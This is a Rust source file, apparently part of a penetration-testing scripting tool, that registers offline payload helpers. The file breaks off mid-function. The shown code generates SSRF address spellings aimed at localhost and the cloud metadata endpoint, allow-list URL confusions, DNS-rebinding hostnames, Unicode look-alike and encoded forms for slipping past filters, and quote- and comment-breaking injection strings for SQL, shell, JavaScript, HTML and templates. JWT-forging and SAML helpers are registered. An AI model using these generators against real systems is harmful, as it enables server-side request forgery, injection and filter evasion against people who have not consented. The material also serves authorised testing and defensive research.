//! Offline helpers for attack scripts: look-alike characters, SSRF address spellings, DNS
//! rebinding hostnames, check/interpreter split forms, serialization fingerprints, SAML
//! encoding/decoding and JWT forging. They send nothing and need no target.

use std::borrow::Cow;
use std::collections::{BTreeMap, HashSet};

use base64::Engine as _;
use flate2::Compression;
use flate2::write::DeflateEncoder;
use hmac::{Hmac, Mac};
use regex::Regex;
use rhai::{Dynamic, Engine, Map};
use sha2::{Sha256, Sha384, Sha512};

use crate::stdlib::{BASE64_STD_LENIENT, BASE64_URL, Fallible, with_bytes, with_text};

/// Registers the offline helpers.
pub(crate) fn register(engine: &mut Engine) {
    engine
        .register_fn("lookalikes", |text: &str| lookalikes(text, &Map::new()))
        .register_fn("lookalikes", |text: &str, opts: Map| {
            lookalikes(text, &opts)
        })
        .register_fn("ip_variants", |target: &str| -> Fallible<Dynamic> {
            ip_variants(target, &Map::new())
        })
        .register_fn(
            "ip_variants",
            |target: &str, opts: Map| -> Fallible<Dynamic> { ip_variants(target, &opts) },
        )
        .register_fn("rebind_hosts", rebind_hosts)
        .register_fn("rebind_decode", rebind_decode)
        .register_fn(
            "border_forms",
            |lang: &str, refused: &str| -> Fallible<Dynamic> {
                border_forms(lang, refused, &Map::new())
            },
        )
        .register_fn(
            "border_forms",
            |lang: &str, refused: &str, opts: Map| -> Fallible<Dynamic> {
                border_forms(lang, refused, &opts)
            },
        )
        .register_fn("deser_fingerprint", |data: Dynamic| -> Fallible<Dynamic> {
            with_text(&data, "deser_fingerprint", deser_fingerprint)?
        })
        .register_fn("saml_decode", |value: &str| -> Fallible<Dynamic> {
            saml_decode(value)
        })
        .register_fn(
            "saml_encode",
            |xml: Dynamic, binding: &str| -> Fallible<String> { saml_encode(&xml, binding, false) },
        )
        .register_fn(
            "saml_encode",
            |xml: Dynamic, binding: &str, urlencode: bool| -> Fallible<String> {
                saml_encode(&xml, binding, urlencode)
            },
        )
        .register_fn(
            "jwt_forge",
            |token: &str, mode: &str| -> Fallible<Dynamic> { jwt_forge(token, mode, &Map::new()) },
        )
        .register_fn(
            "jwt_forge",
            |token: &str, mode: &str, opts: Map| -> Fallible<Dynamic> {
                jwt_forge(token, mode, &opts)
            },
        );
}

fn dyn_from(value: serde_json::Value, func: &str) -> Fallible<Dynamic> {
    serde_json::from_value(value).map_err(|e| format!("{func}: {e}").into())
}

fn get_str(m: &Map, key: &str, default: &str) -> String {
    m.get(key)
        .and_then(|v| v.clone().into_immutable_string().ok())
        .map(|s| s.to_string())
        .unwrap_or_else(|| default.to_owned())
}

fn get_bool(m: &Map, key: &str) -> bool {
    m.get(key)
        .map(|v| v.as_bool().unwrap_or(false))
        .unwrap_or(false)
}

/// The forms that normalise to ASCII letters/signs, per family.
fn fold_tables() -> BTreeMap<&'static str, BTreeMap<String, char>> {
    let mut families: BTreeMap<&'static str, BTreeMap<String, char>> = BTreeMap::new();
    // Best-fit signs a one-byte charset translator writes.
    const BEST_FIT: &[(&str, &str)] = &[
        ("'", "\u{02bc}\u{2019}\u{2018}\u{2032}\u{02b9}\u{02c8}"),
        ("\"", "\u{201d}\u{201c}\u{02ba}\u{2033}\u{301e}"),
        ("`", "\u{02cb}\u{2035}"),
        ("-", "\u{2212}\u{2010}\u{2013}\u{2014}"),
        ("/", "\u{2044}\u{2215}"),
        ("\\", "\u{2216}"),
        ("*", "\u{2217}"),
        ("|", "\u{2223}\u{2758}"),
        (":", "\u{2236}"),
        ("~", "\u{223c}"),
        ("^", "\u{02c4}\u{2303}"),
        ("<", "\u{2329}\u{3008}\u{2039}"),
        (">", "\u{232a}\u{3009}\u{203a}"),
        ("[", "\u{301a}"),
        ("]", "\u{301b}"),
        ("_", "\u{02cd}"),
        (",", "\u{201a}"),
        (".", "\u{2024}"),
    ];
    let best = families.entry("best fit").or_default();
    for (target, signs) in BEST_FIT {
        for c in signs.chars() {
            best.entry((*target).to_owned()).or_insert(c);
        }
    }
    // Case folds for every character whose lowercase or uppercase is ASCII.
    let case = families.entry("case").or_default();
    for cp in 0x80u32..=0x2FFF {
        let Some(c) = char::from_u32(cp) else {
            continue;
        };
        for folded in [
            c.to_lowercase().collect::<String>(),
            c.to_uppercase().collect::<String>(),
        ] {
            if folded.len() == 1 && folded.chars().all(|x| x.is_ascii_alphabetic()) {
                case.entry(folded).or_insert(c);
                break;
            }
        }
    }
    let full = families.entry("fullwidth").or_default();
    for b in b'!'..=b'~' {
        let wide = char::from_u32(u32::from(b) + 0xFEE0).expect("Plane");
        full.entry(char::from(b).to_string()).or_insert(wide);
    }
    let accent = families.entry("accent").or_default();
    const ACCENTS: &[(&str, &str)] = &[
        ("a", "àáâãäåāăą"),
        ("c", "çćĉċč"),
        ("d", "ďđ"),
        ("e", "èéêëēĕėęě"),
        ("g", "ĝğġģ"),
        ("h", "ĥħ"),
        ("i", "ìíîïĩīĭįı"),
        ("j", "ĵ"),
        ("k", "ķ"),
        ("l", "ĺļľŀł"),
        ("n", "ñńņňŉ"),
        ("o", "òóôõöøōŏő"),
        ("r", "ŕŗř"),
        ("s", "śŝşš"),
        ("t", "ţťŧ"),
        ("u", "ùúûüũūŭůűų"),
        ("w", "ŵ"),
        ("y", "ýÿŷ"),
        ("z", "źżž"),
    ];
    for (base, chars) in ACCENTS {
        for (upper, lower) in [base.to_uppercase(), base.to_uppercase()]
            .into_iter()
            .zip([false, true])
        {
            let _ = upper;
            let src = if lower {
                chars
                    .chars()
                    .filter(|c| c.is_lowercase())
                    .collect::<String>()
            } else {
                chars
                    .chars()
                    .filter(|c| c.is_uppercase())
                    .collect::<String>()
            };
            let target = if lower {
                base.to_string()
            } else {
                base.to_uppercase()
            };
            for c in src.chars() {
                accent.entry(target.clone()).or_insert(c);
            }
        }
        // Characters with no uppercase/lowercase distinction still fold to the lowercase base.
        for c in chars.chars() {
            if !c.is_uppercase() && !c.is_lowercase() {
                accent.entry((*base).to_owned()).or_insert(c);
            }
        }
    }
    let special = families.entry("case").or_default();
    for (target, c) in [
        ("k", '\u{212A}'),
        ("K", '\u{212A}'),
        ("s", '\u{017F}'),
        ("S", '\u{017F}'),
        ("i", '\u{0131}'),
        ("I", '\u{0131}'),
        ("i", '\u{0130}'),
        ("I", '\u{0130}'),
    ] {
        special.entry(target.to_owned()).or_insert(c);
    }
    families
}

fn rewrite_lookalike(text: &str, table: &BTreeMap<String, char>, only: &str) -> (String, String) {
    let mut out = String::new();
    let mut plain = Vec::new();
    for c in text.chars() {
        let key = c.to_string();
        if !only.contains(c) {
            out.push(c);
            continue;
        }
        match table.get(&key) {
            Some(form) => out.push(*form),
            None => {
                out.push(c);
                if !plain.contains(&key) {
                    plain.push(key);
                }
            }
        }
    }
    (out, plain.join(""))
}

fn lookalikes(text: &str, opts: &Map) -> Dynamic {
    let only = match opts.get("only") {
        Some(v) => v
            .clone()
            .into_immutable_string()
            .map(|s| s.to_string())
            .unwrap_or_else(|_| text.replace(' ', "")),
        None => text.replace(' ', ""),
    };
    let any_case = get_bool(opts, "any_case") || get_bool(opts, "any-case");
    let mut families = fold_tables();
    if any_case {
        for table in families.values_mut() {
            let extra: Vec<(String, char)> = table
                .iter()
                .filter(|(k, _)| {
                    k.chars().count() == 1 && k.chars().all(|c| c.is_ascii_alphabetic())
                })
                .map(|(k, v)| (k.to_ascii_uppercase(), *v))
                .collect();
            for (k, v) in extra {
                table.entry(k).or_insert(v);
            }
        }
    }
    let mut chars: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for c in text.chars() {
        if only.contains(c) {
            chars.entry(c.to_string()).or_default();
        }
    }
    let mut rows = Vec::new();
    for (family, table) in &families {
        for (c, of) in chars.iter_mut() {
            if let Some(form) = table.get(c) {
                let tag = format!("U+{:04X} {}", u32::from(*form), family);
                if !of.contains(&tag) {
                    of.push(tag);
                }
            }
        }
        let (mapped, plain) = rewrite_lookalike(text, table, &only);
        if mapped == text {
            continue;
        }
        let mut keys: Vec<&String> = table.keys().collect();
        keys.sort_by_key(|k| {
            (
                k.chars().count(),
                !k.chars().all(|c| c.is_alphanumeric()),
                "'\"`\\<>".contains(k.as_str()),
            )
        });
        let shown = keys[0];
        let form = table[shown];
        let how = match *family {
            "case" => "case folding",
            "accent" => "accents removed",
            "best fit" => "one-byte charset",
            _ => "NFKC",
        };
        rows.push(serde_json::json!({
            "family": family,
            "how": how,
            "text": mapped,
            "plain": plain,
            "probe": format!("zq{form}zq"),
            "shows": format!("zq{shown}zq"),
        }));
    }
    rows.sort_by_key(|r| r["plain"].as_str().map_or(0, |s| s.chars().count()));
    let chars_json: BTreeMap<String, String> =
        chars.into_iter().map(|(k, v)| (k, v.join(", "))).collect();
    let value = serde_json::json!({
        "ok": !rows.is_empty(),
        "families": rows,
        "chars": chars_json,
    });
    dyn_from(value, "lookalikes").unwrap_or(Dynamic::UNIT)
}

fn parse_ipv4(s: &str) -> Option<[u8; 4]> {
    let parts: Vec<&str> = s.split('.').collect();
    if parts.len() != 4 {
        return None;
    }
    let mut out = [0u8; 4];
    for (i, p) in parts.iter().enumerate() {
        if p.is_empty() || p.len() > 3 || !p.chars().all(|c| c.is_ascii_digit()) {
            return None;
        }
        let n: u32 = p.parse().ok()?;
        if n > 255 {
            return None;
        }
        out[i] = n as u8;
    }
    Some(out)
}

fn ipv4_form_list(o: [u8; 4]) -> Vec<String> {
    let ip = format!("{}.{}.{}.{}", o[0], o[1], o[2], o[3]);
    let n = u32::from(o[0]) << 24 | u32::from(o[1]) << 16 | u32::from(o[2]) << 8 | u32::from(o[3]);
    let mut forms = vec![
        ip.clone(),
        n.to_string(),
        format!("{n:#x}"),
        format!("0x{n:08x}"),
        o.iter()
            .map(|b| format!("{b:#x}"))
            .collect::<Vec<_>>()
            .join("."),
        o.iter()
            .map(|&b| {
                if b == 0 {
                    "0".to_owned()
                } else {
                    format!("0{b:o}")
                }
            })
            .collect::<Vec<_>>()
            .join("."),
        o.iter()
            .map(|b| format!("{b:04o}"))
            .collect::<Vec<_>>()
            .join("."),
        format!(
            "{}.{}",
            o[0],
            u32::from(o[1]) << 16 | u32::from(o[2]) << 8 | u32::from(o[3])
        ),
        format!(
            "{}.{}.{}",
            o[0],
            o[1],
            u32::from(o[2]) << 8 | u32::from(o[3])
        ),
        format!("[::ffff:{ip}]"),
        format!(
            "[::ffff:{:x}:{:x}]",
            u32::from(o[0]) << 8 | u32::from(o[1]),
            u32::from(o[2]) << 8 | u32::from(o[3])
        ),
        format!("[0:0:0:0:0:ffff:{ip}]"),
        format!("{ip}.nip.io"),
    ];
    if o == [127, 0, 0, 1] {
        for extra in [
            "localhost",
            "localhost.",
            "LOCALHOST",
            "127.1",
            "127.0.1",
            "0",
            "0.0.0.0",
            "[::1]",
            "[::]",
            "[0:0:0:0:0:0:0:1]",
        ] {
            forms.push(extra.to_owned());
        }
    }
    if o == [169, 254, 169, 254] {
        for extra in ["instance-data", "[fd00:ec2::254]"] {
            forms.push(extra.to_owned());
        }
    }
    let mut seen = Vec::new();
    forms.retain(|f| {
        if seen.contains(f) {
            false
        } else {
            seen.push(f.clone());
            true
        }
    });
    forms
}

fn clean_allowed(raw: &str) -> String {
    let value = raw.trim();
    let without_scheme = if let Some((_, rest)) = value.split_once("://") {
        rest
    } else {
        value
    };
    let host = without_scheme.split('/').next().unwrap_or(without_scheme);
    let host = host.split('@').next_back().unwrap_or(host);
    let host = host.trim_start_matches('[').trim_end_matches(']');
    if host.contains(':') && !value.contains("://") && !value.starts_with('[') {
        host.to_owned()
    } else if host.contains(':') {
        format!("[{host}]")
    } else {
        host.to_owned()
    }
}

fn is_ipv4(s: &str) -> bool {
    parse_ipv4(s).is_some()
}

fn confusions(scheme: &str, allowed: &str, target: &str, port: &str, path: &str) -> Vec<String> {
    let t = format!("{target}{port}");
    let a = allowed;
    let is_v6 = target.starts_with('[');
    let mut pairs: Vec<(String, String)> = vec![(format!("{a}@{t}"), format!("{t}@{a}"))];
    if port.is_empty() {
        pairs.push((format!("{a}:80@{t}"), format!("{t}:80@{a}")));
    }
    pairs.extend([
        (format!("{a}%20@{t}"), format!("{t}%20@{a}")),
        (format!("{a} @{t}"), format!("{t} @{a}")),
        (
            format!("{}@{t}", a.to_uppercase()),
            format!("{}@{a}", t.to_uppercase()),
        ),
        (format!("{t}#@{a}"), format!("{a}#@{t}")),
        (format!("{t}?@{a}"), format!("{a}?@{t}")),
        (format!("{t}\\@{a}"), format!("{a}\\@{t}")),
        (format!("{t}%23.{a}"), format!("{a}%23.{t}")),
        (format!("{t}%3f.{a}"), format!("{a}%3f.{t}")),
        (format!("{t}%5c.{a}"), format!("{a}%5c.{t}")),
        (format!("{t}%3a.{a}"), format!("{a}%3a.{t}")),
        (format!("{a}%40{t}"), format!("{t}%40{a}")),
        (format!("{a}%2540{t}"), format!("{t}%2540{a}")),
    ]);
    let mut out: Vec<String> = pairs
        .iter()
        .flat_map(|(x, y)| {
            [
                format!("{scheme}://{x}{path}"),
                format!("{scheme}://{y}{path}"),
            ]
        })
        .collect();
    for enc in ["%2f", "%23", "%3f", "%5c", "%3a", "%00"] {
        for d in [enc.to_owned(), format!("%25{}", &enc[1..])] {
            out.push(format!("{scheme}://{t}{d}@{a}{path}"));
            out.push(format!("{scheme}://{a}{d}@{t}{path}"));
        }
    }
    if !is_v6 {
        if is_ipv4(target) {
            out.push(format!("{scheme}://{a}.{target}.nip.io{port}{path}"));
        } else {
            out.push(format!("{scheme}://{a}.{target}{port}{path}"));
        }
        out.push(format!("{scheme}://{target}.{a}{port}{path}"));
    }
    out.extend([
        format!("{scheme}://{t}/{a}{path}"),
        format!("{scheme}://{t}{path}?{a}"),
        format!("//{t}{path}"),
        format!("{scheme}:/\\{t}{path}"),
    ]);
    let mut seen = Vec::new();
    out.retain(|u| {
        if seen.contains(u) {
            false
        } else {
            seen.push(u.clone());
            true
        }
    });
    out
}

fn ip_variants(target: &str, opts: &Map) -> Fallible<Dynamic> {
    let target = target
        .trim()
        .trim_matches(|c| c == '[' || c == ']')
        .to_owned();
    if target.is_empty() {
        return Err("ip_variants: target is required".into());
    }
    let scheme = get_str(opts, "scheme", "http");
    let path = get_str(opts, "path", "/");
    let path = if path.starts_with('/') {
        path
    } else {
        format!("/{path}")
    };
    let port_raw = get_str(opts, "port", "");
    let port = if port_raw.is_empty() {
        String::new()
    } else {
        if port_raw.chars().all(|c| c.is_ascii_digit())
            && port_raw.parse::<u32>().is_ok_and(|p| p > 0 && p < 65536)
        {
            format!(":{port_raw}")
        } else {
            return Err(format!("ip_variants: bad port {port_raw:?}").into());
        }
    };
    let forms = if let Some(o) = parse_ipv4(&target) {
        ipv4_form_list(o)
    } else if target.contains(':') {
        vec![format!("[{target}]")]
    } else {
        if target.contains(['/', '@', '#', '?', ' ']) {
            return Err(format!(
                "ip_variants: target must be an IPv4 address or bare hostname, got {target:?}"
            )
            .into());
        }
        let mut forms = vec![target.clone(), target.to_uppercase(), format!("{target}.")];
        let mut capitalized = target.clone();
        if let Some(first) = capitalized.get_mut(0..1) {
            first.make_ascii_uppercase();
        }
        forms.push(capitalized);
        let mut seen = Vec::new();
        forms.retain(|f| {
            if seen.contains(f) {
                false
            } else {
                seen.push(f.clone());
                true
            }
        });
        forms
    };
    let urls: Vec<String> = forms
        .iter()
        .map(|f| format!("{scheme}://{f}{port}{path}"))
        .collect();
    let allowed = get_str(opts, "allowed", "");
    let conf = if allowed.trim().is_empty() {
        Vec::new()
    } else {
        confusions(&scheme, &clean_allowed(&allowed), &forms[0], &port, &path)
    };
    dyn_from(
        serde_json::json!({
            "ok": true, "target": target, "ip_forms": forms, "urls": urls, "url_confusions": conf,
        }),
        "ip_variants",
    )
}

fn ipv4_hex(ip: &str) -> Result<String, String> {
    let o = parse_ipv4(ip).ok_or_else(|| format!("not an IPv4 address: {ip:?}"))?;
    Ok(format!("{:02x}{:02x}{:02x}{:02x}", o[0], o[1], o[2], o[3]))
}

fn rebind_hosts(a: &str, b: &str) -> Result<String, String> {
    Ok(format!(
        "{}.{}.rbndr.us",
        ipv4_hex(a.trim())?,
        ipv4_hex(b.trim())?
    ))
}

fn rebind_decode(host: &str) -> Result<Dynamic, String> {
    let mut name = host.trim().trim_end_matches('.').to_ascii_lowercase();
    if let Some((_, rest)) = name.split_once("://") {
        name = rest.to_owned();
    }
    name = name.split('/').next().unwrap_or(&name).to_owned();
    name = name.split(':').next().unwrap_or(&name).to_owned();
    if let Some(stripped) = name.strip_suffix(".rbndr.us") {
        name = stripped.to_owned();
    }
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() != 2
        || parts
            .iter()
            .any(|p| p.len() != 8 || !p.chars().all(|c| c.is_ascii_hexdigit()))
    {
        return Err(format!("expected <8 hex>.<8 hex>[.rbndr.us], got {name:?}"));
    }
    let to_ip = |h: &str| -> String {
        let n = u32::from_str_radix(h, 16).unwrap_or(0);
        format!(
            "{}.{}.{}.{}",
            n >> 24,
            (n >> 16) & 255,
            (n >> 8) & 255,
            n & 255
        )
    };
    dyn_from(
        serde_json::json!({
            "host": format!("{}.{}.rbndr.us", parts[0], parts[1]),
            "a": to_ip(parts[0]), "b": to_ip(parts[1]),
        }),
        "rebind_decode",
    )
    .map_err(|e| e.to_string())
}

type RegionSet = (
    Vec<Region>,
    Vec<&'static str>,
    &'static str,
    Vec<&'static str>,
);

struct Region {
    name: Cow<'static, str>,
    text: Cow<'static, str>,
    open: Cow<'static, str>,
    close: Cow<'static, str>,
}

fn regions(lang: &str) -> Result<RegionSet, String> {
    let r =
        |name: &'static str, text: &'static str, open: &'static str, close: &'static str| Region {
            name: name.into(),
            text: text.into(),
            open: open.into(),
            close: close.into(),
        };
    let out = match lang {
        "sql" => (
            vec![
                r("string", "'X'", "'", "'"),
                r("name", "\"X\"", "\"", "\""),
                r("backtick", "`X`", "`", "`"),
                r("dollar", "$$X$$", "$$", "$$"),
                r("comment", "/*X*/", "/*", "*/"),
                r("line", "-- X\n", "-- ", "\n"),
                r("hash", "#X\n", "#", "\n"),
            ],
            Vec::new(),
            ", ",
            vec!["('X'||R)", "(SELECT 'X', R)"],
        ),
        "shell" => (
            vec![
                r("string", ": 'X'", "'", "'"),
                r("double", ": \"X\"", "\"", "\""),
                r("line", "#X\n", "#", "\n"),
                r("substitution", ": $(: X)", "$(", ")"),
            ],
            Vec::new(),
            "; ",
            vec!["$(: 'X'; R)", "`: 'X'; R`"],
        ),
        "js" => (
            vec![
                r("string", "'X'", "'", "'"),
                r("double", "\"X\"", "\"", "\""),
                r("backtick", "`X`", "`", "`"),
                r("comment", "/*X*/", "/*", "*/"),
                r("line", "//X\n", "//", "\n"),
                r("regex", "/[X]/", "/", "/"),
            ],
            Vec::new(),
            ";",
            vec!["`${'X'+R}`", "('X',R)"],
        ),
        "html" => (
            vec![
                r("text", "X", "", ""),
                r("attribute", "<i title=\"X\">", "\"", "\""),
                r("tag", "<i X>", "<i ", ">"),
                r("comment", "<!--X-->", "<!--", "-->"),
                r("short comment", "<!X>", "<!", ">"),
                r("cdata", "<![CDATA[X]]>", "<![CDATA[", "]]>"),
                r(
                    "textarea",
                    "<textarea>X</textarea>",
                    "<textarea>",
                    "</textarea>",
                ),
                r("style", "<style>X</style>", "<style>", "</style>"),
            ],
            Vec::new(),
            "",
            vec!["<i title=\"X\" R>", "<i title='X' R>", "<i title=X R>"],
        ),
        "template" => (
            vec![
                r("text", "X", "", ""),
                r("string", "{{ 'X' }}", "'", "'"),
                r("double", "{{ \"X\" }}", "\"", "\""),
                r("output", "{{ X }}", "{{", "}}"),
                r("statement", "{% X %}", "{%", "%}"),
                r("comment", "{# X #}", "{#", "#}"),
                r("raw", "{% raw %}X{% endraw %}", "{% raw %}", "{% endraw %}"),
            ],
            vec!["output", "statement"],
            "",
            vec![
                "{{ 'X' ~ R }}",
                "{{ \"X\", R }}",
                "{% if 'X' and R %}1{% endif %}",
            ],
        ),
        "erb" => (
            vec![
                r("text", "X", "", ""),
                r("string", "<%= 'X' %>", "'", "'"),
                r("double", "<%= \"X\" %>", "\"", "\""),
                r("output", "<%= X %>", "<%=", "%>"),
                r("comment", "<%# X %>", "<%#", "%>"),
                r("literal", "<%% X %>", "<%%", "%>"),
                r("html comment", "<!-- X -->", "<!--", "-->"),
            ],
            vec!["output"],
            "",
            vec!["<%= 'X' + R %>", "<% x = 'X'; R %>"],
        ),
        "none" => (Vec::new(), Vec::new(), "", Vec::new()),
        other => {
            return Err(format!(
                "border_forms: unknown lang {other:?} (sql, shell, js, html, template, erb, none)"
            ));
        }
    };
    Ok(out)
}

fn pct_encode_all_but_unreserved(s: &str) -> String {
    let mut out = String::new();
    for &b in s.as_bytes() {
        if b.is_ascii_alphanumeric() || b"-_.~".contains(&b) {
            out.push(char::from(b));
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

fn pct_encode_all(s: &str) -> String {
    s.as_bytes().iter().map(|b| format!("%{b:02X}")).collect()
}

fn word_forms(refused: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let wide = |s: &str| -> String {
        s.chars()
            .map(|c| {
                if ('!'..='~').contains(&c) {
                    char::from_u32(u32::from(c) + 0xFEE0).unwrap_or(c)
                } else {
                    c
                }
            })
            .collect()
    };
    out.push(("case".into(), refused.to_uppercase()));
    out.push(("case".into(), refused.to_lowercase()));
    let mut swap = String::new();
    for c in refused.chars() {
        if c.is_uppercase() {
            swap.extend(c.to_lowercase());
        } else {
            swap.extend(c.to_uppercase());
        }
    }
    out.push(("case".into(), swap));
    out.push(("fullwidth".into(), wide(refused)));
    let chars: Vec<char> = refused.chars().collect();
    for (i, c) in chars.iter().enumerate() {
        let w = wide(&c.to_string());
        if w != c.to_string() {
            let mut s: String = chars[..i].iter().collect();
            s.push_str(&w);
            s.extend(chars[i + 1..].iter());
            out.push(("fullwidth one".into(), s));
        }
        for fold in match c.to_ascii_lowercase() {
            's' => vec!['\u{017F}'],
            'k' => vec!['\u{212A}'],
            'i' => vec!['\u{0131}', '\u{0130}'],
            _ => vec![],
        } {
            let mut s: String = chars[..i].iter().collect();
            s.push(fold);
            s.extend(chars[i + 1..].iter());
            out.push(("folding letter".into(), s));
        }
    }
    // remove/split a word in the middle
    let mut words = Vec::new();
    let mut start = None;
    for (i, c) in refused.char_indices() {
        if c.is_alphanumeric() || c == '_' {
            start.get_or_insert(i);
        } else if let Some(s) = start.take()
            && i - s >= 2
        {
            words.push((s, i));
        }
    }
    if let Some(s) = start
        && refused.len() - s >= 2
    {
        words.push((s, refused.len()));
    }
    for (s, e) in words {
        let word = &refused[s..e];
        let mid = word.chars().count() / 2;
        let split_at = word.char_indices().nth(mid).map(|(i, _)| i).unwrap_or(0);
        let head = &word[..split_at];
        let tail = &word[split_at..];
        out.push((
            "removed once".into(),
            format!("{}{}{}{}{}", &refused[..s], head, word, tail, &refused[e..]),
        ));
        for (name, sp) in [
            ("NUL", "\0"),
            ("zero width", "\u{200b}"),
            ("soft hyphen", "\u{00ad}"),
            ("LF", "\n"),
        ] {
            out.push((
                format!("split by {name}"),
                format!("{}{}{}{}{}", &refused[..s], head, sp, tail, &refused[e..]),
            ));
        }
    }
    if !refused.is_empty() {
        let mid = refused.chars().count() / 2;
        let at = refused.char_indices().nth(mid).map(|(i, _)| i).unwrap_or(0);
        out.push((
            "removed once".into(),
            format!("{}{}{}", &refused[..at], refused, &refused[at..]),
        ));
    }
    let url = pct_encode_all_but_unreserved(refused);
    out.push(("encoded url".into(), url.clone()));
    out.push(("encoded url_all".into(), pct_encode_all(refused)));
    out.push((
        "encoded double_url".into(),
        pct_encode_all_but_unreserved(&url),
    ));
    out.push((
        "encoded unicode_u".into(),
        refused
            .chars()
            .map(|c| format!("%u{:04X}", u32::from(c)))
            .collect(),
    ));
    out.push((
        "encoded html_dec".into(),
        refused
            .chars()
            .map(|c| format!("&#{};", u32::from(c)))
            .collect(),
    ));
    out.push((
        "encoded html_hex".into(),
        refused
            .chars()
            .map(|c| format!("&#x{:x};", u32::from(c)))
            .collect(),
    ));
    let js = |hex: bool| {
        refused
            .chars()
            .map(|c| {
                let cp = u32::from(c);
                if hex && cp < 0x100 {
                    format!("\\x{cp:02x}")
                } else if cp <= 0xFFFF {
                    format!("\\u{cp:04x}")
                } else {
                    let v = cp - 0x10000;
                    format!(
                        "\\u{:04x}\\u{:04x}",
                        0xD800 + (v >> 10),
                        0xDC00 + (v & 0x3FF)
                    )
                }
            })
            .collect::<String>()
    };
    out.push(("encoded js_hex".into(), js(true)));
    out.push(("encoded js_unicode".into(), js(false)));
    out.push((
        "encoded base64".into(),
        base64::engine::general_purpose::STANDARD.encode(refused.as_bytes()),
    ));
    out.push(("encoded hex".into(), hex::encode(refused.as_bytes())));
    out
}

/// Most bytes of a text `border_forms` is given, and most regions beside those of the language:
/// some forms change one letter each, and every region is put into every other one.
const MAX_FORM_TEXT: usize = 1024;
const MAX_REGIONS: usize = 32;

fn border_forms(lang: &str, refused: &str, opts: &Map) -> Fallible<Dynamic> {
    let (mut rs, code_only, default_join, hosts) =
        regions(lang).map_err(Into::<Box<rhai::EvalAltResult>>::into)?;
    let inner = get_str(opts, "inner", "");
    let join = opts
        .get("join")
        .and_then(|v| v.clone().into_immutable_string().ok())
        .map(|s| s.to_string())
        .unwrap_or_else(|| default_join.to_owned());
    if [refused, &inner, &join]
        .iter()
        .any(|text| text.len() > MAX_FORM_TEXT)
    {
        return Err(format!("border_forms: a text has more than {MAX_FORM_TEXT} bytes").into());
    }
    if let Some(extra) = opts.get("region") {
        let specs: Vec<String> = match extra.clone().into_array() {
            Ok(a) => a
                .iter()
                .filter_map(|v| {
                    v.clone()
                        .into_immutable_string()
                        .ok()
                        .map(|s| s.to_string())
                })
                .collect(),
            Err(_) => vec![
                extra
                    .clone()
                    .into_immutable_string()
                    .map(|s| s.to_string())
                    .unwrap_or_default(),
            ],
        };
        if specs.len() > MAX_REGIONS || specs.iter().any(|spec| spec.len() > MAX_FORM_TEXT) {
            return Err(format!(
                "border_forms: at most {MAX_REGIONS} regions of {MAX_FORM_TEXT} bytes each"
            )
            .into());
        }
        for spec in specs {
            let spec = spec.replace("\\n", "\n");
            let Some((name, text)) = spec.split_once('=') else {
                return Err(format!(
                    "border_forms: region {spec:?}: write NAME=OPENXCLOSE with one X"
                )
                .into());
            };
            if text.matches('X').count() != 1 {
                return Err(format!(
                    "border_forms: region {spec:?}: write NAME=OPENXCLOSE with one X"
                )
                .into());
            }
            let (open, close) = text.split_once('X').unwrap_or(("", ""));
            rs.push(Region {
                name: name.to_owned().into(),
                text: text.to_owned().into(),
                open: open.to_owned().into(),
                close: close.to_owned().into(),
            });
        }
    }
    let mut out: Vec<(String, String)> = Vec::new();
    for outer in &rs {
        if code_only.contains(&&*outer.name) {
            continue;
        }
        for other in &rs {
            if other.open.is_empty() || outer.name == "text" {
                continue;
            }
            if outer.name != other.name
                && !outer.close.is_empty()
                && (other.open.contains(&*outer.close) || other.close.contains(&*outer.close))
            {
                continue;
            }
            let first = outer.text.replace('X', &other.open);
            let last = outer.text.replace('X', &other.close);
            let family = format!("{}>{}", outer.name, other.name);
            if outer.name == other.name {
                if other.open != other.close
                    && !outer.close.is_empty()
                    && !other.open.contains(&*outer.close)
                {
                    out.push((
                        format!("nested {}", outer.name),
                        format!("{first}{join}{refused}"),
                    ));
                    out.push((
                        format!("nested {}", outer.name),
                        format!(
                            "{first}{join}{refused}{join}{}",
                            outer.text.replace('X', "")
                        ),
                    ));
                }
                continue;
            }
            out.push((
                family.clone(),
                format!("{first}{join}{refused}{join}{last}"),
            ));
            out.push((family.clone(), format!("{first}{join}{refused}")));
            out.push((
                family.clone(),
                format!("{last}{join}{refused}{join}{first}"),
            ));
        }
        if outer.close.chars().count() == 1 && "'\"`".contains(&*outer.close) {
            for escaped in [
                "\\".to_owned(),
                format!("\\{}", outer.close),
                format!("{}{}{}", outer.close, outer.close, "\\"),
            ] {
                let piece = outer.text.replace('X', &escaped);
                out.push((
                    format!("{} escape", outer.name),
                    format!("{piece}{join}{refused}{join}{piece}"),
                ));
            }
        }
        if outer.close == "\n" {
            for (name, end) in [
                ("LF", "\n"),
                ("CR", "\r"),
                ("VT", "\u{000b}"),
                ("FF", "\u{000c}"),
                ("NUL", "\0"),
                ("NEL", "\u{0085}"),
                ("U+2028", "\u{2028}"),
                ("U+2029", "\u{2029}"),
            ] {
                out.push((
                    format!("line end {name}"),
                    format!(
                        "{}{}",
                        outer.text.replace("X\n", &format!("x{end}")),
                        refused
                    ),
                ));
            }
        }
    }
    if !inner.is_empty() {
        for host in &hosts {
            for other in &rs {
                if other.open.is_empty() {
                    continue;
                }
                for border in [&*other.open, &*other.close] {
                    if ["", "'", "\"", "\n"].contains(&border) {
                        continue;
                    }
                    out.push((
                        format!("same tag>{}", other.name),
                        host.replace('X', border).replace('R', &inner),
                    ));
                }
            }
        }
    }
    out.extend(word_forms(refused));
    let mut seen = HashSet::from([refused.to_owned()]);
    let mut families: BTreeMap<String, (usize, usize)> = BTreeMap::new();
    let mut forms = Vec::new();
    for (family, form) in out {
        if !seen.insert(form.clone()) {
            continue;
        }
        let e = families.entry(family.clone()).or_insert((0, 0));
        e.0 += 1;
        e.1 += 1;
        forms.push(serde_json::json!({"family": family, "form": form}));
    }
    let limit: i64 = opts.get("limit").and_then(|v| v.as_int().ok()).unwrap_or(0);
    let total = forms.len();
    if limit > 0 && forms.len() > limit as usize {
        forms.truncate(limit as usize);
    }
    let fam: BTreeMap<String, String> = families
        .into_iter()
        .map(|(k, (p, m))| (k, format!("{p}/{m}")))
        .collect();
    dyn_from(
        serde_json::json!({
            "ok": true, "checked": false, "total": total, "families": fam, "forms": forms,
        }),
        "border_forms",
    )
}

fn class_bytes(b: &[u8]) -> (&'static str, String) {
